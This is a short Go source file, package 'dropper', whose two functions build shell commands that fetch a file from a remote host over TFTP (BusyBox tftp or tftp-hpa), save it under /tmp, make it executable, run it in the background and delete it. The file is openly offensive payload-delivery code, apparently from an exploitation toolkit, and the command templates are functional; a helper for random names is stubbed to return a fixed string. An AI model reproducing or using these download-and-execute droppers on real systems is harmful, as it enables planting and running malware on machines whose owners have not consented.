package dropper

import (
	"fmt"
)

// TFTPBusybox downloads a remote file with the BusyBox tftp client, executes it, and deletes it.
func TFTPBusybox(lhost string, lport int, downloadFile string) string {
	output := "/tmp/" + randLetters()

	return fmt.Sprintf("(tftp -g -r %s -l %s %s %d && chmod +x %s && %s; rm -f %s) &",
		downloadFile, output, lhost, lport, output, output, output)
}

// TFTPHpa downloads a remote file with the tftp-hpa client, executes it, and deletes it.
func TFTPHpa(lhost string, lport int, downloadFile string) string {
	output := "/tmp/" + randLetters()

	return fmt.Sprintf("(tftp %s %d -m binary -c get %s %s && chmod +x %s && %s; rm -f %s) &",
		lhost, lport, downloadFile, output, output, output, output)
}

func randLetters() string { return "abc" }
